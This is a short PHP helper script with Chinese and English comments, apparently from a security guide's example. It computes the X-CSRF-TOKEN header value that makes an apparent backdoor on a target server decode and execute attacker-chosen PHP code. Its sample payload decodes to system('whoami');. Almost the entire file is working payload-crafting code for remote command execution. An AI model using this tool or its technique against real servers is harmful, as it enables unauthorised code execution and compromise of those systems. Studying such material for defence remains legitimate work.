<?php
// Demo for Guide 12.3 Example 3 Decoder (decode.php) | 手册 12.3 样例三解密辅助脚本
// 通过已知的 Token($t) 和目标结果($r) 反推出 X-CSRF-TOKEN($v)
// 用法 Usage: POST token=<第一步获得的Token>&out=<目标PHP代码的Base64>
// 例如: token=a2b3fca92539495e&out=c3lzdGVtKCd3aG9hbWknKTsg
function decrypt_token($r, $t) {
    $v = "";
    for ($x = 0; $x < strlen($r); $x++) {
        if (($x + 1) % strlen($t) != 0) {
            $v .= chr(ord(substr($r, $x, $x + 1)) ^ ord(substr($t, $x % strlen($t), ($x + 1) % strlen($t))));
        } else {
            $v .= chr(ord(substr($r, $x, $x + 1)) ^ ord(substr($t, $x % strlen($t), 16)));
        }
    }
    return $v;
}

// 已知的 $t 和 $r 的值
$t = $_POST['token'];  // 已知的 $t 的值
$r = $_POST['out'];    // "c3lzdGVtKCd3aG9hbWknKTsg" 已知的 $r 的值

// 解密已知的 $r 值得到 $v
$v = decrypt_token($r, $t);
echo base64_encode($v);
